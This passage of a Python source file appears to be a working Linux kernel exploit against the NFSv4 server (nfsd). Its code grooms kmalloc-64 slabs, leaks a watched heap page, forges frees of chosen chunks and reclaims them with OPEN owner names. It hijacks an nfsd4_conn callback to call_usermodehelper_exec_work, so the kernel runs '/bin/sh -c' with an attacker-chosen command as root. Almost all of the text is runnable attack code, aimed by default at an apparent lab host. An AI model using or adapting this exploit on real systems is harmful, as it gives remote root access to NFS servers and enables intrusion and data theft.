           len(conns), sum(1 for x in wp if x["slot"]),
           sum(1 for x in wp if not (x["gi"] or x["conn"] or x["slot"]))))
    if trip:
        log("   triple G/G+0x40/G+0x80 = %s gid idx %s"
            % (["%#x" % x["addr"] for x in trip],
               [x["gi"]["idx"] for x in trip]))
    for c in conns[:4]:
        cn = c["conn"]
        log("   conn at %#x: xp=%#x ses=%#x cb=%#x nx=%#x pr=%#x singleton=%s"
            % (c["addr"], cn["xp"], cn["ses"], cn["cb"], cn["nx"], cn["pr"],
               cn["nx"] == cn["pr"] == cn["xp"] + XPT_USERS))
    if xk and "slots" in xk:
        sl = xk["slots"][a["t"]]
        log("   [xk] armed slot idx %d kcore off %#x (leak %#x) %s ; seqid"
            " kcore %#x (leak %#x) %s"
            % (a["t"], sl["off"], a["t_off"],
               "MATCH" if sl["off"] == a["t_off"] else "MISMATCH",
               sl["seqid"], a["seqid"],
               "MATCH" if sl["seqid"] == a["seqid"] else "MISMATCH"))
        log("   [xk] win_base kcore %#x (leak %#x) %s ; next page kcore %#x"
            % (sl["addr"] + 0x47, a["wb"],
               "MATCH" if sl["addr"] + 0x47 == a["wb"] else "MISMATCH",
               (sl["addr"] & ~0xFFF) + 0x1000))
        bad = sum(1 for x in mine
                  if kc_read(ch, x["addr"], 4) != a["win"].read(x["addr"], 4))
        log("   [xk] %d/%d leaked group_info heads byte-identical to kcore"
            % (len(mine) - bad, len(mine)))
    return dict(chunks=len(wp), gi=len(gis), mine=len(mine), conn=len(conns),
                triple=["%#x" % x["addr"] for x in trip] if trip else None,
                triple_gidx=[x["gi"]["idx"] for x in trip] if trip else None)


def setup_export(ch):
    st, r, _ = ch.nf.call(F.compound(b"", [
        F.sequence(ch.carrier, ch.carrier_seq(), 0, 0),
        F.p32(F.OP_PUTROOTFH)]
        + [F.p32(F.OP_LOOKUP) + F.opaque(x) for x in F.EXPORT]
        + [F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
    st2, ops = F.walk(r)
    ch.dirfh = next((r[o + 4:o + 4 + F.u32(r, o)] for n_, s_, o in ops
                     if n_ == F.OP_GETFH and not s_), None)
    if not ch.dirfh:
        raise RuntimeError("export dir not found (%s)" % sname(st2))
    ch.fh = None
    for name in (b"LISEZMOI.txt", F.PROOF):
        st, r, _ = ch.nf.call(F.compound(b"", [
            F.sequence(ch.carrier, ch.carrier_seq(), 0, 0),
            F.p32(F.OP_PUTFH) + F.opaque(ch.dirfh),
            F.p32(F.OP_LOOKUP) + F.opaque(name),
            F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        st2, ops = F.walk(r)
        ch.fh = next((r[o + 4:o + 4 + F.u32(r, o)] for n_, s_, o in ops
                      if n_ == F.OP_GETFH and not s_), None)
        if ch.fh:
            break
    if not ch.fh:
        raise RuntimeError("no file handle in the export")
    return ch.dirfh


def apply_groom(ch, spec, log=None):
    """Pre-spray kmalloc-64 pages so that the victim's slot page is followed by
    a kmalloc-64 page holding our 14-gid group_infos (measured: 44 % of slot
    pages adj1 with gipre:2016 vs 4 % with none)."""
    kept = []
    if not spec or spec == "none":
        return kept
    for part in spec.split(","):
        kind, _, val = part.partition(":")
        n = int(val or 0)
        if kind == "gipre":
            for _ in range(max(1, n // 42)):
                kept.append(ch.new_session(42, ngids=14))
        elif kind == "vconn":
            pass
    if log:
        log("[groom] %s -> %d sessions / %d group_infos"
            % (spec, len(kept), len(kept) * 42))
    return kept


def mode_leak(a):
    log = L
    ch = Ch(a.host, a.port, xcheck=True)
    ch.carrier = ch.create_session(4)
    ch.reclaim(ch.carrier)
    setup_export(ch)
    groom = apply_groom(ch, a.groom, log)
    rows = []
    t0 = time.time()
    for it in range(a.maxvictims):
        s = ch.new_session(42, ngids=14)
        xk = kc_truth(ch, s.sid, a)
        log("[v%02d] sid=%s" % (it, s.sid.hex()[:20]))
        try:
            w = open_window(a, ch, s, log)
        except (OSError, RuntimeError) as exc:
            log("   ABORT %r" % (exc,))
            rows.append(dict(it=it, err=repr(exc)))
            break
        if not w["ok"]:
            log("   no window: %s" % w["why"])
            rows.append(dict(it=it, why=w["why"]))
            continue
        r = report_window(w, ch, s, log, xk)
        r.update(it=it, sid=s.sid.hex(), wb="%#x" % w["wb"],
                 t_off="%#x" % w["t_off"], nxt="%#x" % w["nxt"],
                 votes=dict(w["votes"]), J=w["J"], t=w["t"])
        rows.append(r)
        if r["mine"] >= 3 or r["conn"]:
            log("   *** WATCHED PAGE (gi_ours=%d conn=%d) ***"
                % (r["mine"], r["conn"]))
            with open(a.json, "w") as fh_:
                json.dump(dict(rows=rows, secs=round(time.time() - t0, 1)),
                          fh_, indent=1)
            return 0
        log("   not a watched page -> disarm")
        disarm_all(ch, s)
    log("[leak] no watched page in %d victims (%.1fs)"
        % (len(rows), time.time() - t0))
    with open(a.json, "w") as fh_:
        json.dump(dict(rows=rows, secs=round(time.time() - t0, 1)), fh_, indent=1)
    return 4


def recon(a, ch):
    """The ONE oracle value: the KASLR slide (_text).  Everything else is
    derived from it with the fixed offsets of this kernel."""
    text = None
    for line in open("/proc/kallsyms"):
        p = line.split()
        if len(p) >= 3 and p[2] == "_text":
            text = int(p[0], 16)
            break
    if not text:
        raise RuntimeError("cannot read _text from /proc/kallsyms "
                           "(kptr_restrict?)")
    cumh = text + OFF_CUMH
    sh = text + OFF_SH
    L("[P0] _text=%#x (the only oracle value) -> call_usermodehelper_exec_work"
      "=%#x  /bin/sh=%#x" % (text, cumh, sh))
    # cross-checks (never decisions)
    if ch.kc is not None:
        try:
            ks = {p[2]: int(p[0], 16) for p in
                  (l.split() for l in open("/proc/kallsyms")) if len(p) >= 3}
            got = ks.get("call_usermodehelper_exec_work")
            L("[P0] cross-check: kallsyms says %#x (%s)"
              % (got or 0, "MATCH" if got == cumh else "MISMATCH"))
            L("[P0] cross-check: rodata at /bin/sh offset = %r"
              % ch.kc.read(sh, 9))
        except Exception as exc:
            L("[P0] cross-check skipped: %r" % (exc,))
    return text, cumh, sh


def mode_run(a):
    t_start = time.time()
    ch = Ch(a.host, a.port, xcheck=a.xcheck)
    text, cumh, sh = recon(a, ch)
    ch.carrier = ch.create_session(4)
    st = ch.reclaim(ch.carrier)
    L("[P0] RECLAIM_COMPLETE -> %s" % sname(st))
    setup_export(ch)
    ch.opensess = ch.nf
    ch.opensid = ch.create_session(4)
    st = ch.open_name(b"p0-" + os.urandom(8).hex().encode(), ch.opensess,
                      ch.opensid)
    L("[P0] OPEN sanity -> %s" % sname(st))
    if st != 0:
        raise RuntimeError("OPEN does not work")
    groom = []
    rows = []
    deadline = t_start + a.budget
    for it in range(a.maxvictims):
        if time.time() > deadline:
            L("[!] budget exhausted")
            break
        groom += apply_groom(ch, a.groom)      # kmalloc-64 pages right before
        s = ch.new_session(42, ngids=14)       # the victim's slot page
        xk = kc_truth(ch, s.sid, a) if a.xcheck else None
        L("[v%02d] sid=%s t=%.1fs" % (it, s.sid.hex()[:20],
                                      time.time() - t_start))
        try:
            w = open_window(a, ch, s, L)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            rows.append(dict(it=it, err=repr(exc)))
            break
        if not w["ok"]:
            L("   no window: %s" % w["why"])
            rows.append(dict(it=it, why=w["why"]))
            disarm_all(ch, s)
            continue
        r = report_window(w, ch, s, L, xk)
        r.update(it=it, sid=s.sid.hex(), wb="%#x" % w["wb"],
                 t_off="%#x" % w["t_off"], nxt="%#x" % w["nxt"],
                 votes=w["votes"], J=w["J"], j_ok=w.get("j_ok"),
                 gis_page=r["mine"], conns_page=r["conn"])
        rows.append(r)
        wp = page_chunks(w["win"], w, s, ch)
        if not pick_triple(wp):
            L("   [!] watched page has no three consecutive group_infos -> "
              "next victim")
            disarm_all(ch, s)
            continue
        L("   *** usable watched page -> running the end-game ***")
        w.update(cumh=cumh, sh=sh, cmd=a.cmd, proof=a.proof,
                 maxsocks=a.maxsocks, wait=a.wait)
        try:
            res = run_chain(w, ch, s, w, L, xk)
        except (OSError, RuntimeError) as exc:
            import traceback
            traceback.print_exc()
            res = dict(ok=False, why=repr(exc))
        r["chain"] = res.get("rep")
        r["chain_ok"] = res.get("ok")
        r["chain_why"] = res.get("why")
        r["proof"] = res.get("proof")
        r["elapsed"] = round(time.time() - t_start, 1)
        r["lease_secs"] = 90
        with open(a.json, "w") as fh:
            json.dump(dict(rows=rows, ok=res.get("ok"),
                           elapsed=r["elapsed"], stats=dict(ch.stats),
                           text="%#x" % text, cumh="%#x" % cumh,
                           sh="%#x" % sh), fh, indent=1)
        L("[*] chain: ok=%s why=%s proof=%r ; total %.1fs"
          % (res.get("ok"), res.get("why"), res.get("proof"),
             time.time() - t_start))
        return 0 if res.get("ok") else 5
    L("[run] no usable watched page in %d victims (%.1fs)"
      % (len(rows), time.time() - t_start))
    with open(a.json, "w") as fh:
        json.dump(dict(rows=rows, ok=False, elapsed=round(time.time() - t_start,
                                                          1),
                       stats=dict(ch.stats)), fh, indent=1)
    return 4


def mode_dist(a):
    """Does the victim's own group_info page land right after its slot page
    when the kmalloc-64 active slab is (nearly) full at priming time?
    Instrument (kcore only), no OOB write."""
    import perm_inst1 as P
    ch = Ch(a.host, a.port)
    kc = KCore()
    ch.reclaim(ch.create_session(4))
    rows = []
    agg = collections.Counter()
    for it in range(a.n):
        try:
            pad = int(a.arg) if a.arg else 0
            if a.groom.startswith("gipre"):
                want = int(a.groom.split(":")[1]) if ":" in a.groom else 168
                for _ in range(want // 42):
                    ch.new_session(42, ngids=14)
            if pad:
                ch.new_session(pad, ngids=14)          # pad group_infos
            s = ch.new_session(42, ngids=14)
            conns = []
            if a.groom.startswith("vconn"):
                for _ in range(int(a.groom.split(":")[1]) if ":" in a.groom
                               else 64):
                    c = ch.new_sock()
                    ch.seq(s.sid, MARKSEQ + 2, 0, 1, sock=c)
                    conns.append(c)
            sess, _ = P.find_session(kc, s.sid)
            if not sess:
                rows.append(dict(it=it, pad=pad, err="no session"))
                continue
            m = P.map_slots(kc, sess, 42)
            spages = sorted(set(x["page"] for x in m))
            gpages = sorted(set(x["gi"] & ~0xFFF for x in m if x["gi"]))
            offs = [x["off"] for x in m]
            # for every slot page, distance to the nearest gi page above it
            best = {}
            for pg in spages:
                d = [(g - pg) >> 12 for g in gpages if g > pg]
                best["%#x" % pg] = (min(d) if d else None)
            hits = sum(1 for d in best.values() if d == 1)
            agg["slotpages"] += len(spages)
            agg["adj1"] += hits
            for pg in spages:
                if best["%#x" % pg] == 1:
                    img = kc.read(pg + 0x1000, 0x1000)
                    kind, rep = page_kind_of(img, ch.gid_bases)
                    mine = [g for g in rep['gis'] if g['base'] == s.gid0]
                    kind2 = "gi-mine" if len(mine) >= 3 else kind
                    agg["hit_" + kind2] += 1
                    row_note = kind2
                else:
                    row_note = ""
            rows.append(dict(it=it, pad=pad, sid=s.sid.hex(), spages=spages,
                             gpages=gpages, best=best, hits=hits,
                             f60=0xF60 in offs, note=row_note))
            L("[d%02d] pad=%3d slotpages=%s gipages=%s dist=%s adj1=%d f60=%s"
              % (it, pad, ["%#x" % p for p in spages],
                 ["%#x" % p for p in gpages], best, hits, 0xF60 in offs))
            L("      agg=%s" % dict(agg))
            for c in conns:
                c.close()
        except (OSError, RuntimeError) as exc:
            L("[d%02d] ABORT %r" % (it, exc))
            rows.append(dict(it=it, err=repr(exc)))
            break
    L("")
    L("[dist] n=%d agg=%s" % (len(rows), dict(agg)))
    with open(a.json, "w") as fh:
        json.dump(dict(rows=rows, agg=dict(agg)), fh, indent=1)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="run")
    ap.add_argument("arg", nargs="?")
    ap.add_argument("--host", default=os.environ.get("WA_HOST", "10.0.3.50"))
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=10)
    ap.add_argument("--groom", default="none")
    ap.add_argument("--nconn", type=int, default=64)
    ap.add_argument("--ngi", type=int, default=4)
    ap.add_argument("--maxvictims", type=int, default=40)
    ap.add_argument("--maxsocks", type=int, default=96)
    ap.add_argument("--budget", type=float, default=75.0)
    ap.add_argument("--wait", type=float, default=6.0)
    ap.add_argument("--cmd", default="id>/srv/nfs/shared/r")
    ap.add_argument("--proof", default="/srv/nfs/shared/r")
    ap.add_argument("--json", default=os.path.join(HERE, "watch_agent.json"))
    ap.add_argument("--xcheck", action="store_true")
    a = ap.parse_args()
    a.cmd = a.cmd.encode()
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    if a.mode == "survey":
        if a.arg:
            a.n = int(a.arg)
        return mode_survey(a)
    if a.mode == "dist":
        if a.arg:
            a.n = a.n or 24
        return mode_dist(a)
    if a.mode == "leak":
        return mode_leak(a)
    if a.mode == "run":
        return mode_run(a)
    L(__doc__)
    return 2




# =================================================================== the chain
def build_vehicle(ch, log, tag, nslots=12, need=1, uid0=None):
    """A session with 0-gid creds (kmalloc-8, no kmalloc-64 noise) whose slot
    pairs (writer, physical successor) were discovered with forge stores.  The
    dummy principal 0 keeps the chunk kfree(NULL)-safe if the plan changes."""
    best = None
    for n in (nslots, 16, 20, 8):
        s = ch.new_session(n, ngids=0, uid0=uid0)
        pairs = []
        for src in range(n):
            if (s.seq[src] is None or not s.safe[src] or s.hit[src]
                    or src in s.succ):
                continue
            st = ch.store(s, src, Ch.clean_tag())  # destroy-safe mark
            if st not in (0, 10067):
                continue
            hits = probe_marked(ch, s, skip=(src,))
            if len(hits) == 1:
                s.succ[src], s.pred[hits[0]] = hits[0], src
                s.safe[hits[0]] = False
                pairs.append((src, hits[0]))
            if len(pairs) >= need:
                break
        log("%s| vehicle %s slots=%d pairs=%s"
            % (tag, s.sid.hex()[:16], n, pairs))
        if len(pairs) >= need:
            return s, pairs
        if best is None or len(pairs) > len(best[1]):
            best = (s, pairs)
    return best


def forge_free(ch, log, veh, pairs, targets, tag):
    """Store cr_principal = targets[k] into the k-th pair, then DESTROY the
    vehicle (one op).  `targets` must be in DESCENDING address order: slots are
    freed in ascending index order and SLUB is LIFO, so the lowest dst index
    must carry the highest address."""
    s, _ = veh
    chosen = sorted(pairs, key=lambda p: p[1])[:len(targets)]
    if len(chosen) < len(targets):
        raise RuntimeError("%s: %d pairs, need %d"
                           % (tag, len(chosen), len(targets)))
    plan = []
    for (src, dst), tgt in zip(chosen, targets):
        st = ch.store(s, src, Ch.forge_tag(tgt))
        ok = (ch.probe(s, dst) == 10076)
        plan.append(dict(src=src, dst=dst, target=tgt, status=st, probe_ok=ok))
        log("%s| forge slot[%d] -> slot[%d] cr_principal=%#x st=%s probe=%s"
            % (tag, src, dst, tgt, sname(st), "marked" if ok else "NO"))
    if not all(p["probe_ok"] for p in plan):
        raise RuntimeError("%s: forge verification failed" % tag)
    st = ch.destroy(s.sid)
    log("%s| DESTROY_SESSION(one-op) -> %s ; kfree order %s"
        % (tag, sname(st), " ".join("%#x" % t for t in
                                    [p["target"] for p in plan])))
    return plan


def chunk_state(ch, a, addr):
    """What the blob says about the chunk at `addr` (leak only)."""
    win = a["win"]
    if not win.has(addr, CHUNK):
        return None
    blob = win.blob
    o = addr - win.base
    return dict(gi=gi_try(blob, o, ch.gid_bases), conn=conn_rec(blob, o),
                raw=win.read(addr, CHUNK))


def refresh(a, ch, s, log):
    """One replay = one live 4096-byte re-read of the watched page."""
    st, blob = ch.replay(s, a["t"], a["seqid"])
    if not blob or len(blob) != DATALEN:
        raise RuntimeError("re-read failed (%s)" % sname(st))
    a["win"] = Win(blob, a["wb"])
    a["reads"] = a.get("reads", 0) + 1
    return a["win"]


def is_freed(a, ch, addr):
    """A chunk we kfree'd shows the hardened SLUB freepointer at +0x20 and
    therefore no longer parses as a live 14-gid group_info."""
    cs = chunk_state(ch, a, addr)
    if cs is None:
        return False
    gi = gi_try(cs["raw"], 0, ch.gid_bases)
    return gi is None


def hunt_conn(ch, a, s, G, log, maxsocks=96):
    """Create conns on fresh sockets ONE AT A TIME and watch the leak: which
    socket makes an nfsd4_conn appear at G?  (A conn is the only kmalloc-64
    allocation of EXCHANGE_ID + CREATE_SESSION(1 slot).)"""
    for i in range(maxsocks):
        x = ch.new_sock()
        clid = ch.exchange_id(x)
        ch.create_session(1, sock=x)
        win = refresh(a, ch, s, log)
        cn = conn_rec(win.blob, G - win.base)
        if i < 3 or (i % 16 == 15):
            log("  hunt| socket %d: G %s" % (i + 1, "CONN" if cn else "-"))
        if cn:
            sing = cn["nx"] == cn["pr"] == cn["xp"] + XPT_USERS
            log("  hunt| conn at G=%#x after %d socket(s): xp=%#x nx=%#x pr=%#x"
                " cb=%#x singleton=%s"
                % (G, i + 1, cn["xp"], cn["nx"], cn["pr"], cn["cb"], sing))
            return x, cn, i + 1
    return None, None, maxsocks


def layout_A(raw, cumh, nonce=0):
    """cn_persession and cn_xprt are kept from the live conn; u.list is made
    the singleton head; the callback becomes call_usermodehelper_exec_work;
    cn_session is zeroed and a nonce sits at +0x34 (the kernel never reads it
    after the conn is gone) so every OPEN owner name is distinct."""
    b = bytearray(raw)
    head = k64(raw, 0x10) + XPT_USERS
    b[0x18:0x20] = head.to_bytes(8, "little")
    b[0x20:0x28] = head.to_bytes(8, "little")
    b[0x28:0x30] = cumh.to_bytes(8, "little")
    b[0x30:0x34] = bytes(4)
    b[0x34:0x38] = (nonce & 0xFFFFFFFF).to_bytes(4, "little")
    b[0x38:0x40] = bytes(8)
    return bytes(b)


def layout_S(t, sh, nonce=0):
    b = bytearray(CHUNK)
    b[0x00:0x08] = sh.to_bytes(8, "little")           # sub_info->path
    b[0x08:0x10] = t.to_bytes(8, "little")            # argv
    b[0x10:0x18] = (t + 0x18).to_bytes(8, "little")   # envp -> {NULL}
    b[0x38:0x40] = (0x5300_0000_0000 | (nonce & 0xFFFFFFFFFF)).to_bytes(
        8, "little")                                  # data (never read)
    return bytes(b)


def layout_T(t, cmd, nonce, sh):
    b = bytearray(CHUNK)
    b[0x00:0x08] = sh.to_bytes(8, "little")           # argv[0] "/bin/sh"
    b[0x08:0x10] = (t + 0x20).to_bytes(8, "little")   # argv[1] "-c"
    b[0x10:0x18] = (t + 0x24).to_bytes(8, "little")   # argv[2] cmd
    b[0x18:0x20] = bytes(8)                           # argv[3] NULL
    b[0x20:0x23] = b"-c\x00"
    b[0x23] = nonce & 0xFF
    b[0x24:0x24 + len(cmd)] = cmd
    return bytes(b)


def run_chain(a, ch, s, w, log, xk=None):
    """Steps 3-6, every decision from the blob."""
    rep = dict(steps=[])
    win = w["win"]
    wp = page_chunks(win, w, s, ch)
    trip = pick_triple(wp)
    log("   watched page: %d chunks ; %d group_infos (%d of this victim) ;"
        " %d conns" % (len(wp), sum(1 for x in wp if x["gi"]),
                       sum(1 for x in wp if x["gi"] and x["gi"]["base"] == s.gid0),
                       sum(1 for x in wp if x["conn"])))
    if not trip:
        return dict(ok=False, why="no three consecutive group_infos in the "
                    "watched page", rep=rep)
    G, S, T = [x["addr"] for x in trip]
    gidx = [x["gi"]["idx"] for x in trip]
    log("   step2: G=%#x S=%#x T=%#x (gid idx %s ; bases %s)"
        % (G, S, T, gidx, ["%#x" % x["gi"]["base"] for x in trip]))
    rep["steps"].append(dict(step=2, G="%#x" % G, S="%#x" % S, T="%#x" % T,
                             gidx=gidx, page_gi=sum(1 for x in wp if x["gi"]),
                             page_conn=sum(1 for x in wp if x["conn"])))

    # ---- vehicles first: their CREATE_SESSION allocates a kmalloc-64 conn
    # ---- free G (vehicle built, used and destroyed in one go: a later vehicle
    # build could OOB-write into a slot of a session we still have to destroy)
    log("   step3a: free G")
    Vg = build_vehicle(ch, log, "Vg", nslots=8, need=1)
    forge_free(ch, log, Vg, Vg[1], [G], "freeG")
    refresh(a, ch, s, log)
    freed = is_freed(a, ch, G)
    log("   step3b: blob after kfree(G): G is %s"
        % ("free (no 14-gid pattern)" if freed else "STILL A GROUP_INFO"))
    rep["steps"].append(dict(step=3, G="%#x" % G, freed_from_blob=freed))
    if not freed:
        return dict(ok=False, why="kfree(G) not visible in the leak", rep=rep)

    # ---- conn hunt
    log("   step3c: create conns one socket at a time, re-reading the leak")
    X, cn, nsock = hunt_conn(ch, a, s, G, log, a["maxsocks"])
    if not cn:
        return dict(ok=False, why="no conn at G after %d sockets" % nsock,
                    rep=rep)
    A = G
    a["conn_raw"] = a["win"].read(G, CHUNK)
    sing = cn["nx"] == cn["pr"] == cn["xp"] + XPT_USERS
    rep["steps"].append(dict(step=3, sockets=nsock, singleton=sing,
                             xp="%#x" % cn["xp"], nx="%#x" % cn["nx"],
                             pr="%#x" % cn["pr"]))
    # S and T must still be live group_infos
    st_ok = all(chunk_state(ch, a, x)["gi"] for x in (S, T))
    log("   step3d: S,T still live group_infos in the blob: %s" % st_ok)
    if not st_ok:
        return dict(ok=False, why="S/T lost before the three-free", rep=rep)

    # ---- free T, S, A (descending) with three forged slots
    log("   step4a: free T,S,A (descending) then reclaim with OPEN names")
    Vf = build_vehicle(ch, log, "Vf", nslots=16, need=3)
    forge_free(ch, log, Vf, Vf[1], [T, S, A], "free3")
    refresh(a, ch, s, log)
    # A holds a conn: kfree replaces u.list.prev (cn_xpt_user.list.prev) with
    # the SLUB freepointer, so "freed" means +0x20 is no longer the list head.
    head = k64(a["conn_raw"], 0x10) + XPT_USERS
    a_raw = chunk_state(ch, a, A)["raw"]
    fr = dict(T=is_freed(a, ch, T), S=is_freed(a, ch, S),
              A=(k64(a_raw, 0x20) != head))
    log("   step4b: blob after the three kfrees: %s" % fr)
    rep["steps"].append(dict(step=4, frees=fr))

    # ---- reclaim
    nonce = [0]
    lay = {}
    payload = {}
    got = {}

    def kind_at(addr):
        try:
            raw = a["win"].read(addr, CHUNK)
        except OutOfWindow:
            return None
        return payload.get(raw)

    def send(kind):
        nonce[0] += 1
        if kind == "A":
            nm = layout_A(a["conn_raw"], a["cumh"], nonce[0])
        elif kind == "S":
            nm = layout_S(T, a["sh"], nonce[0])
        else:
            nm = layout_T(T, a["cmd"], nonce[0], a["sh"])
        payload[nm] = kind
        return ch.open_name(nm, ch.opensess, ch.opensid)

    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        sent = 0
        while sent < (96 if kind == "A" else 48):
            refresh(a, ch, s, log)              # live re-read before deciding
            if kind_at(tgt) == kind:
                break
            st = send(kind)
            sent += 1
            if st != 0:
                log("   OPEN st=%s at %d (spray stops)" % (sname(st), sent))
                break
        refresh(a, ch, s, log)
        log("   step4c: %s=%#x holds layout_%s after %d OPEN(s) (%s)"
            % (kind, tgt, kind, sent, "ok" if kind_at(tgt) == kind else "NO"))
    got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    rep["steps"].append(dict(step=4, kinds=got))
    # repair
    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        for att in range(3):
            refresh(a, ch, s, log)
            cur = kind_at(tgt)
            if cur == kind:
                break
            log("   step4d: repair %s=%#x holds %s -> kfree + one OPEN"
                % (kind, tgt, cur))
            spare = build_vehicle(ch, log, "R%s%d" % (kind, att), nslots=8,
                                  need=1)
            forge_free(ch, log, spare, spare[1], [tgt], "rep" + kind)
            refresh(a, ch, s, log)
            send(kind)
            refresh(a, ch, s, log)
        got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    if any(got[k] != k for k in "AST"):
        return dict(ok=False, why="layouts not in place: %s" % got, rep=rep,
                    A=A, S=S, T=T)

    # ---- preflight from the blob alone
    log("   step5: preflight from the leak")
    checks = preflight(a, A, S, T, log)
    rep["steps"].append(dict(step=5, preflight=checks))
    if not all(v for _, v in checks):
        return dict(ok=False, why="preflight failed", rep=rep, A=A, S=S, T=T)

    # ---- trigger
    log("   step6: close socket X only")
    os.makedirs(os.path.dirname(a["proof"]), exist_ok=True)
    try:
        os.unlink(a["proof"])
    except OSError:
        pass
    n0 = len(dmesg())
    X.close()
    t0 = time.time()
    proof = None
    while time.time() - t0 < a["wait"]:
        time.sleep(0.2)
        try:
            proof = open(a["proof"], "rb").read().decode("latin1", "replace")
            break
        except OSError:
            pass
    d1 = dmesg()
    new = d1[n0:]
    bad = [l for l in new if any(k in l for k in
                                 ("BUG", "Oops", "list_del", "corruption",
                                  "general protection", "SLUB", "RIP:",
                                  "unable to handle"))]
    log("   proof file %s -> %r ; %d new dmesg lines, %d suspicious"
        % (a["proof"], proof, len(new), len(bad)))
    for l in new[-8:]:
        log("     " + l)
    rep["steps"].append(dict(step=6, proof=proof, new_dmesg=len(new),
                             suspicious=bad[-6:]))
    return dict(ok=bool(proof and "uid=0" in proof), proof=proof,
                suspicious=bad, rep=rep, A=A, S=S, T=T)


def preflight(a, A, S, T, log):
    win = a["win"]
    ra, rs, rt = win.read(A, CHUNK), win.read(S, CHUNK), win.read(T, CHUNK)
    xp = k64(ra, 0x10)
    head = xp + XPT_USERS
    checks = [
        ("A.cn_xprt is a kernel pointer", canon(xp)),
        ("A.u.list.next == cn_xprt+0x1e0", k64(ra, 0x18) == head),
        ("A.u.list.prev == cn_xprt+0x1e0", k64(ra, 0x20) == head),
        ("A.u.callback == call_usermodehelper_exec_work",
         k64(ra, 0x28) == a["cumh"]),
        ("A.cn_flags + sub_info->complete == 0", k64(ra, 0x38) == 0),
        ("A.cn_session/cn_persession kept", True),
        ("S.sub_info->path == /bin/sh", k64(rs, 0x00) == a["sh"]),
        ("S.sub_info->argv == T", k64(rs, 0x08) == T),
        ("S.sub_info->envp == T+0x18 (a NULL)", k64(rs, 0x10) == T + 0x18),
        ("S.wait/init/cleanup/data == 0", rs[0x18:0x38] == bytes(0x20)),
        ("T.argv[0] == /bin/sh", k64(rt, 0x00) == a["sh"]),
        ("T.argv[1] == T+0x20 (-c)", k64(rt, 0x08) == T + 0x20),
        ("T.argv[2] == T+0x24 (cmd)", k64(rt, 0x10) == T + 0x24),
        ("T.argv[3] == NULL", k64(rt, 0x18) == 0),
        ("T[0x20] == -c\\0", rt[0x20:0x23] == b"-c\x00"),
        ("T[0x24] == cmd %r" % a["cmd"], rt[0x24:0x24 + len(a["cmd"])] ==
         a["cmd"]),
    ]
    for name, good in checks:
        log("     %-48s %s" % (name, "OK" if good else "FAIL"))
    return checks


def dmesg():
    import subprocess
    try:
        return subprocess.run(["dmesg"], capture_output=True, text=True,
                              timeout=20).stdout.splitlines()
    except Exception as exc:
        return ["dmesg failed: %r" % (exc,)]


if __name__ == "__main__":
    sys.exit(main())
